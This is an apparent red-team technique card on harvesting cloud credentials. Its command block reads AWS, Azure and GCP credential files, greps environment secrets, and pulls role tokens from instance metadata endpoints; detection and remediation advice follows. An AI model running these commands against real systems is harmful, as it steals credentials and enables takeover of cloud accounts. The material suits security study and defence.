---
id: CA-CLOUD-CRED-FILES
title: "Cloud Credential Files, Environment Variables & Instance Metadata"
category: credential-access
attack: ["T1552.001", "T1552.005", "T1552.004"]
platforms: ["cloud", "linux", "container"]
tags: ["aws", "azure", "gcp", "imds", "secrets"]
tools: ["awscli", "az", "gcloud", "curl", "trufflehog"]
risk: medium
---
# Cloud Credential Files, Environment Variables & Instance Metadata

> **ATT&CK:** T1552.001, T1552.005, T1552.004 · **Category:** Credential Access · **Platforms:** cloud, linux, container · **OPSEC risk:** medium

## Overview

Cloud workloads hold credentials in predictable places: CLI/SDK profile files (~/.aws/credentials, ~/.azure, ~/.config/gcloud), injected environment variables (common in CI runners and containers), private key files, and the link-local Instance Metadata Service (IMDS) that mints short-lived tokens for the instance's attached role or managed identity. On a compromised instance or via SSRF, harvesting these yields keys and tokens that pivot straight into the cloud control plane. IMDS-sourced role credentials are a favourite because they require no password and inherit the instance's permissions.

## Commands

```bash
# Harvest static CLI credential/config and cached-token files for all three major providers (modern Azure CLI caches tokens in ~/.azure/msal_token_cache.json).
cat ~/.aws/credentials ~/.aws/config ~/.azure/msal_token_cache.json ~/.config/gcloud/credentials.db 2>/dev/null
# Pull secrets injected into the process environment (prevalent in CI/CD and containers).
env | grep -iE 'AWS_|AZURE_|GOOGLE_|GCP_|_TOKEN|_KEY|SECRET|PASSWORD'
# AWS IMDSv2: fetch a session token, then read the instance-role credential names.
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"); curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Azure IMDS: request a management-plane access token for the attached managed identity.
curl -s -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# GCP metadata: pull the default service-account OAuth token.
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
# Validate harvested AWS credentials and reveal the principal/account scope.
aws sts get-caller-identity
# Scan a filesystem, repo clone or image layer for additional verified leaked keys at scale.
trufflehog filesystem <PATH> --results=verified
```

## Detection & OPSEC

Reading local files and env vars is low-telemetry on the host unless EDR/FIM watches ~/.aws, ~/.config/gcloud and similar paths. The loud signal is credential USE, which the control plane logs: AWS CloudTrail records sts:GetCallerIdentity/AssumeRole and GuardDuty raises UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.* when instance-role creds are used from an IP outside the instance/VPC; Azure surfaces it in Entra ID sign-in and Activity logs; GCP in Cloud Audit Logs. SSRF-driven IMDS hits originating from a web/app process, or IMDS reachable beyond network hop-limit 1, are strong indicators.

## Remediation

Enforce IMDSv2 with hop limit 1 and disable IMDSv1. Scope instance roles and managed identities to least privilege with short token TTLs. Replace long-lived static keys in files/env vars with short-lived federated credentials (OIDC / workload identity federation) and a managed secrets store (AWS Secrets Manager, Azure Key Vault, GCP Secret Manager). Restrict egress to the metadata endpoint, continuously scan code and images with trufflehog/gitleaks, and alert on GuardDuty InstanceCredentialExfiltration findings and credential use from unexpected ASNs/IPs.

## References

- https://attack.mitre.org/techniques/T1552/005/
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html
- https://docs.aws.amazon.com/guardduty/latest/ug/guardduty_finding-types-iam.html

